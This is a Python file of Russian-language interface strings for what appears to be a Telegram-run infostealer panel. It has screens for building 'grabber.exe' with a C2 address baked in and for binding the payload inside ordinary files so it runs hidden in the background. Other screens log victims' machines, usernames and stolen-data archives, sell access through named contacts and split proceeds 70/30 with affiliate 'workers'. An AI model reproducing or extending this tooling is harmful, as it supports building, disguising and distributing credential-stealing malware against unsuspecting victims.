from __future__ import annotations

# One visual language for every screen:
#
#   <emoji> <b>заголовок</b>
#   <i>подзаголовок</i>
#
#   <blockquote>строки данных, у каждой свой смайлик</blockquote>
#
#   <emoji> подсказка, что делать дальше
#
# Every emoji carries meaning: it names the field or the action. Nothing is
# sprinkled for decoration, and every block stays inside Telegram's HTML subset
# (<b>, <i>, <code>, <blockquote>) — anything else is shown as raw tags.

# Panel ------------------------------------------------------------------

MAIN = (
    "<b>{name}</b>\n"
    "<i>🎛 панель управления</i>\n"
    "\n"
    "<blockquote>"
    "🗂 сборок · <b>{builds}</b>\n"
    "🚀 запусков · <b>{runs}</b>\n"
    "📥 отчётов · <b>{uploads}</b>"
    "</blockquote>\n"
    "\n"
    "👇 <i>выбери раздел</i>"
)

MAIN_NO_BRAND = (
    "<b>🎛 Панель управления</b>\n"
    "<i>имя и описание ещё не заданы</i>\n"
    "\n"
    "<blockquote>"
    "🗂 сборок · <b>{builds}</b>\n"
    "🚀 запусков · <b>{runs}</b>\n"
    "📥 отчётов · <b>{uploads}</b>"
    "</blockquote>\n"
    "\n"
    "🎨 <i>открой <b>Брендинг</b> — поставить имя, описание и фото</i>"
)

# Branding ---------------------------------------------------------------

BRANDING = (
    "🎨 <b>Брендинг</b>\n"
    "<i>как бот выглядит для людей</i>\n"
    "\n"
    "<blockquote>"
    "🪪 имя · <b>{name}</b>\n"
    "📝 описание · {bio}\n"
    "🖼 фото на старте · {avatar}"
    "</blockquote>\n"
    "\n"
    "💡 <i>имя и описание уходят в бота сразу, фото висит над панелью после /start</i>"
)

BRAND_EMPTY = "—"

BRAND_ASK_NAME = (
    "✏️ <b>Имя бота</b>\n"
    "<i>до 64 символов</i>\n"
    "\n"
    "Пришли новое имя — оно станет профилем бота и заголовком панели.\n"
    "\n"
    "<blockquote>💡 например · <code>Ollie Panel</code></blockquote>"
)

BRAND_ASK_BIO = (
    "📝 <b>Описание</b>\n"
    "<i>до 512 символов</i>\n"
    "\n"
    "Пришли текст — его видно в профиле бота до нажатия «Старт».\n"
    "\n"
    "<blockquote>💡 например · <code>сборки, склейка, логи</code></blockquote>"
)

BRAND_ASK_AVATAR = (
    "🖼 <b>Фото на старте</b>\n"
    "<i>баннер над панелью</i>\n"
    "\n"
    "Пришли картинку — она станет тем кадром, который висит над меню после /start.\n"
    "\n"
    "<blockquote>📎 PNG · JPG · WebP или фото из галереи\n"
    "⚖️ до 10 МБ, любое соотношение</blockquote>"
)

BRAND_NAME_SAVED = "✅ <b>Имя сохранено</b>\n\n🪪 <b>{name}</b>{note}"
BRAND_BIO_SAVED = "✅ <b>Описание сохранено</b>{note}"
BRAND_AVATAR_SAVED = (
    "🖼 <b>Фото обновлено</b>\n"
    "\n"
    "Вот так панель выглядит при /start — рабочий экран ниже."
)
BRAND_AVATAR_RESET = "🗑 фото убрано — панель снова текстом"
BRAND_NAME_EMPTY = "✏️ пустое имя не подходит"
BRAND_BIO_EMPTY = "📝 пустое описание не подходит"
BRAND_BAD_IMAGE = "🖼 нужна картинка: фото или файл с изображением"
BRAND_TOO_BIG = "⚖️ картинка больше 10 МБ — пришли поменьше"
BRAND_TELEGRAM_REFUSED_NAME = (
    "\n\n⚠️ <i>Telegram не дал сменить имя: <code>{error}</code></i>"
)
BRAND_TELEGRAM_REFUSED_BIO = (
    "\n\n⚠️ <i>Telegram не дал сменить описание: <code>{error}</code></i>"
)
BRAND_TELEGRAM_NO_FILE = "⚠️ Telegram не отдал картинку: <code>{error}</code>"
BRAND_ADMIN_ONLY = "🎨 брендинг меняет только админ"

# Build ------------------------------------------------------------------

BUILD_MENU = (
    "🛠 <b>Сборка</b>\n"
    "<i>конфиг, запакованный в exe</i>\n"
    "\n"
    "<blockquote>"
    "⚙️ текущий C2 подставляется в конфиг\n"
    "🎨 своя иконка и имя файла\n"
    "📦 готовый exe сюда же в чат"
    "</blockquote>\n"
    "\n"
    "📁 <i>прошлые сборки — в <b>Мои сборки</b>, с числом запусков</i>"
)

BUILD_ASK_NAME = (
    "🛠 <b>Новая сборка</b>\n"
    "<i>шаг 1 из 2 — имя</i>\n"
    "\n"
    "Пришли имя файла: так будет называться exe и метка в логах.\n"
    "\n"
    "<blockquote>💡 например · <code>invoice_2026</code></blockquote>"
)

BUILD_ASK_ICON = (
    "🖼 <b>Иконка exe</b>\n"
    "<i>шаг 2 из 2</i>\n"
    "\n"
    "Пришли картинку — она станет иконкой твоего файла.\n"
    "\n"
    "<blockquote>📎 PNG или JPG, лучше квадратная\n⏭ не нужна — жми «Без иконки»</blockquote>"
)

BUILD_ICON_BAD = "🖼 нужна картинка: PNG, JPG или файл с картинкой"
BUILD_ICON_TOO_BIG = "⚖️ картинка больше 8 МБ — пришли поменьше"
BUILD_PROGRESS = "🛠 <b>Сборка</b>\n\n<i>⏳ пакую конфиг в exe…</i>"

BUILD_DONE = (
    "✅ <b>Готово</b>\n"
    "\n"
    "<blockquote>"
    "🪪 имя · <b>{name}</b>\n"
    "🆔 id · <code>{id}</code>\n"
    "⚖️ размер · {size}\n"
    "🎨 иконка · {icon}"
    "</blockquote>\n"
    "\n"
    "📎 файл ниже — отдавай как есть\n"
    "📊 запуски и отчёты придут в <b>Логи</b>"
)

BUILD_FAILED = "⚠️ <b>Сборка не пошла</b>\n\n<code>{error}</code>"
BUILD_LIST_EMPTY = (
    "📁 <b>Мои сборки</b>\n"
    "\n"
    "<blockquote>🫙 пока пусто</blockquote>\n"
    "\n"
    "🛠 собери первый exe в разделе <b>Сборка</b>"
)
BUILD_LIST_HEAD = (
    "📁 <b>Мои сборки</b>\n"
    "<i>жми на сборку — пришлю файл</i>\n"
    "\n"
)
BUILD_NOT_FOUND = "📁 сборка не найдена"
BUILD_FILE_GONE = "🗑 файл сборки удалён с диска"

BUILD_NO_GRABBER = (
    "⚠️ <b>Нет grabber.exe</b>\n"
    "\n"
    "Собери его:\n"
    "<code>cd stealer && cmake -S . -B build -G \"Visual Studio 17 2022\" -A x64 "
    "&& cmake --build build --config Release</code>"
)

# Merge ------------------------------------------------------------------

MERGE_INTRO = (
    "🧩 <b>Склейка</b>\n"
    "<i>твой файл снаружи, сборка внутри</i>\n"
    "\n"
    "<blockquote>"
    "📎 пришли файл — картинку, pdf, документ, чужой exe\n"
    "👀 снаружи он откроется как обычно\n"
    "🚀 нагрузка стартует рядом, в фоне"
    "</blockquote>\n"
    "\n"
    "⚖️ <i>лимит Telegram на файл боту — 20 МБ</i>"
)

MERGE_PICK = (
    "🧩 <b>Склейка</b>\n"
    "<i>шаг 2 из 2 — что внутрь</i>\n"
    "\n"
    "<blockquote>📎 файл принят · <b>{name}</b> ({size})</blockquote>\n"
    "\n"
    "👇 выбери сборку"
)

MERGE_DONE = (
    "✅ <b>Склейка готова</b>\n"
    "\n"
    "<blockquote>"
    "📎 снаружи · <b>{name}</b>\n"
    "📦 внутри · <b>{build}</b>\n"
    "⚖️ размер · {size}"
    "</blockquote>\n"
    "\n"
    "👀 файл открывается как обычно, нагрузка стартует в фоне"
)

MERGE_NO_BUILDS = (
    "⚠️ <b>Сборок ещё нет</b>\n"
    "\n"
    "🛠 собери exe в разделе <b>Сборка</b> и возвращайся."
)

MERGE_NO_STUB = (
    "⚠️ <b>Нет stub.exe</b>\n"
    "\n"
    "Собери его:\n"
    "<code>cd tgbot/stub && cmake -S . -B build -G \"Visual Studio 17 2022\" -A x64 "
    "&& cmake --build build --config Release</code>"
)

MERGE_BAD_FILE = "📎 нужен файл документом — не текст и не фото"
MERGE_TOO_BIG = (
    "⚠️ <b>Слишком большой файл</b>\n"
    "\n"
    "<blockquote>"
    "📎 твой · <b>{size}</b>\n"
    "⚖️ лимит бота · <b>{limit}</b> на один файл"
    "</blockquote>"
)
MERGE_WORK = "🧩 <b>Склейка</b>\n\n<i>⏳ склеиваю…</i>"
MERGE_FAILED = "⚠️ <b>Склейка не пошла</b>\n\n<code>{error}</code>"
MERGE_NO_DOWNLOAD = (
    "⚠️ Telegram не отдал файл: <code>{error}</code>\n"
    "⚖️ лимит бота — {limit} на один файл"
)
MERGE_BAD_SELECT = "👇 выбери сборку кнопкой ниже"
MERGE_HOST_LOST = "📎 файл потерян, начни заново"
MERGE_NOT_FOUND = "📁 сборка не найдена"

# Logs -------------------------------------------------------------------

LOG_START = (
    "🚀 <b>Запуск</b>\n"
    "\n"
    "<blockquote>"
    "📦 сборка · <b>{label}</b>\n"
    "🆔 id · <code>{build}</code>\n"
    "💻 машина · <code>{host}</code>\n"
    "👤 пользователь · <code>{user}</code>\n"
    "🕒 время · {time}"
    "</blockquote>"
)

LOG_UPLOAD = (
    "📦 <b>Снято</b>\n"
    "\n"
    "<blockquote>"
    "📦 сборка · <b>{label}</b>\n"
    "🆔 id · <code>{build}</code>\n"
    "💻 машина · <code>{host}</code>\n"
    "👤 пользователь · <code>{user}</code>\n"
    "⚖️ размер · {size}\n"
    "🕒 время · {time}"
    "</blockquote>\n"
    "\n"
    "🗜 архив с папками данных — файлом ниже"
)

LOGS_HEAD = (
    "📊 <b>Логи</b>\n"
    "<i>свежие сверху</i>\n"
    "\n"
)
LOGS_EMPTY = (
    "📊 <b>Логи</b>\n"
    "\n"
    "<blockquote>🫙 тихо</blockquote>\n"
    "\n"
    "🚀 как только сборка запустится или пришлёт данные — всё появится здесь"
)
LOG_LINE = "{icon} <b>{event}</b> · {host}\\{user} · <code>{time}</code>\n"
LOG_DETAIL = "   └ <code>{text}</code>\n\n"

LOG_PERCENT_WORKER = (
    "\n\n🤝 <b>под процентами</b> · воркер {who}\n"
    "👇 жми «Принять» — лог закрепится за тобой, воркеру уйдёт уведомление"
)
LOG_PERCENT_START = "\n\n🤝 воркер {who}"
LOG_TAKEN_HEAD = (
    "📦 <b>Снято</b>\n"
    "\n"
    "<blockquote>"
    "🛡 взял · {admin}\n"
    "🕒 время · {time}"
    "</blockquote>"
)
LOG_TAKEN_ALREADY = "🤝 лог уже взят — {admin}"
LOG_TAKEN_DONE = "✅ лог твой, воркеру ушло"
LOG_TAKEN_MISSING = "📊 лог не найден"
LOG_TAKEN_NOT_PERCENT = "📊 это не лог под процентами"
LOG_TAKEN_ADMIN_ONLY = "🛡 лог забирает только админ"
LOG_ARCHIVE_GONE = "🗑 архив с диска уже удалён"
LOG_NOT_FOUND = "📊 лог не найден"
LOG_STALE = "📊 кнопка устарела"
LOG_SENT = "📤 отправлено"
LOG_DIGEST_FAILED = "⚠️ не собралось: {error}"
LOG_PART_FAILED = "⚠️ не отправилось {name}: {error}"

# Access (join requests) -------------------------------------------------

# Shown to anyone the panel has not admitted yet — before the request, while it
# waits, and after a rejection. An approved user never sees it.
ACCESS_SALE = (
    "🛒 <b>Купить доступ к боту</b>\n"
    "\n"
    "<blockquote>"
    "💬 писать · @teausd\n"
    "💬 писать · @PerooRami"
    "</blockquote>\n"
    "\n"
)

ACCESS_INTRO = (
    "🔒 <b>Доступ по заявке</b>\n"
    "<i>бот закрыт, пускают по одобрению</i>\n"
    "\n"
    "<blockquote>"
    "📨 жми кнопку ниже — заявка сразу уйдёт админам\n"
    "✅ как только её примут, откроется панель"
    "</blockquote>"
)

ACCESS_PENDING = (
    "⏳ <b>Заявка на рассмотрении</b>\n"
    "\n"
    "<blockquote>"
    "🆔 твой id · <code>{user_id}</code>\n"
    "🕒 подана · {when}\n"
    "📌 статус · <i>ждём админа</i>"
    "</blockquote>\n"
    "\n"
    "🔔 ответ придёт сюда же — или просто жми /start"
)

ACCESS_SENT = (
    "📨 <b>Заявка отправлена</b>\n"
    "\n"
    "<blockquote>"
    "🆔 твой id · <code>{user_id}</code>\n"
    "📌 статус · <i>ждём админа</i>"
    "</blockquote>\n"
    "\n"
    "🔔 ответ придёт сюда же, присылать больше ничего не нужно"
)

ACCESS_REJECTED = (
    "⛔ <b>Заявка отклонена</b>\n"
    "\n"
    "<blockquote>"
    "🆔 твой id · <code>{user_id}</code>\n"
    "🕒 решение · {when}"
    "</blockquote>\n"
    "\n"
    "🔁 если это ошибка — подай заново"
)

ACCESS_USER_REJECTED = (
    "⛔ <b>Заявка отклонена</b>\n"
    "\n"
    "🔁 если считаешь, что это ошибка — подай заново: /start"
)

ACCESS_USER_PERCENT = (
    "🤝 <b>Вы были приняты под проценты!</b>\n"
    "\n"
    "<blockquote>"
    "📊 расклад · <b>70/30 в сторону воркера</b>\n"
    "🛠 сборки и склейка открыты\n"
    "📤 логи уходят админам автоматически"
    "</blockquote>\n"
    "\n"
    "👇 панель уже ниже"
)

WORKER_LOG_TAKEN = (
    "✅ <b>Ваш лог был взят</b>\n"
    "\n"
    "<blockquote>"
    "🛡 взял · {admin}\n"
    "📌 статус · <b>вбиваем</b>"
    "</blockquote>"
)

WORKER_LOG_TAKEN_UNREACHABLE = (
    "⚠️ <b>Воркеру не доставлено</b>\n"
    "\n"
    "👤 {who} не открывал бота — уведомление про взятый лог не ушло."
)

ACCESS_UNREACHABLE = (
    "⚠️ <b>Не доставлено</b>\n"
    "\n"
    "👤 {who} не открывал бота — написать ему нельзя, пока он сам не нажмёт /start.\n"
    "✅ решение сохранено."
)

ACCESS_ALREADY = "✅ доступ уже открыт"

ACCESS_CARD = (
    "📨 <b>Новая заявка</b>\n"
    "<i>кто-то просится в бота</i>\n"
    "\n"
    "<blockquote>"
    "👤 {who}\n"
    "🕒 подана · {when}"
    "</blockquote>\n"
    "\n"
    "👇 принять, принять под проценты или отклонить"
)

ACCESS_CARD_PERCENT_TAG = "\n\n🤝 <i>принят под проценты · 70/30 в сторону воркера</i>"

ACCESS_CARD_DECIDED = (
    "📨 <b>Заявка</b>\n"
    "\n"
    "<blockquote>👤 {who}</blockquote>\n"
    "\n"
    "📌 решение · <b>{status}</b>\n"
    "🛡 разобрал · <code>{admin}</code>"
)

ACCESS_LIST = (
    "👥 <b>Доступ</b>\n"
    "<i>кто просится и кто уже внутри</i>\n"
    "\n"
    "<blockquote>"
    "⏳ ждёт · <b>{pending}</b>\n"
    "✅ открыт · <b>{approved}</b>\n"
    "🤝 под процентами · <b>{percent}</b>\n"
    "⛔ отклонено · <b>{rejected}</b>"
    "</blockquote>\n"
    "\n"
    "👇 жми на заявку — карточка с решением"
)

ACCESS_EMPTY = (
    "👥 <b>Доступ</b>\n"
    "\n"
    "<blockquote>🫙 заявок нет</blockquote>\n"
    "\n"
    "🔔 всё, что придёт, появится здесь и прилетит уведомлением"
)

ACCESS_ADMIN_ONLY = "🛡 заявки разбирает только админ"
ACCESS_NOT_FOUND = "🔍 заявка не найдена"
ACCESS_DECIDED = "✅ готово"
ACCESS_ALREADY_SENT = "📨 заявка уже отправлена"
ACCESS_SENT_TOAST = "✅ заявка отправлена"
ACCESS_GATE_CLOSED = "🔒 доступ по заявке — жми /start"

ACCESS_STATUS_RU = {
    "pending": "ждёт решения",
    "approved": "открыт",
    "percent": "принят под проценты",
    "rejected": "отклонён",
}

# Broadcast --------------------------------------------------------------

MM_ADMIN_ONLY = "🛡 рассылку делает только админ"
MM_NEED_TEXT = (
    "📣 <b>Рассылка</b>\n"
    "\n"
    "Пришли текст вместе с командой:\n"
    "<code>/mm ваш текст</code>"
)
MM_DONE = (
    "📣 <b>Рассылка ушла</b>\n"
    "\n"
    "<blockquote>"
    "👥 получателей · <b>{total}</b>\n"
    "✅ дошло · <b>{delivered}</b>\n"
    "⚠️ не дошло · <b>{failed}</b>"
    "</blockquote>"
)

# Shared -----------------------------------------------------------------

CANCELLED = "✖️ отменено"
UNKNOWN = "🤔 не понял — жми /start"
STALE_BUTTON = "🕸 кнопка устарела — жми /start"
NEED_TEXT = "✏️ нужен текст: пришли его сообщением"
NEED_TEXT_NAME = "✏️ нужно текстовое имя файла"
ERROR_HEAD = "⚠️ ошибка"
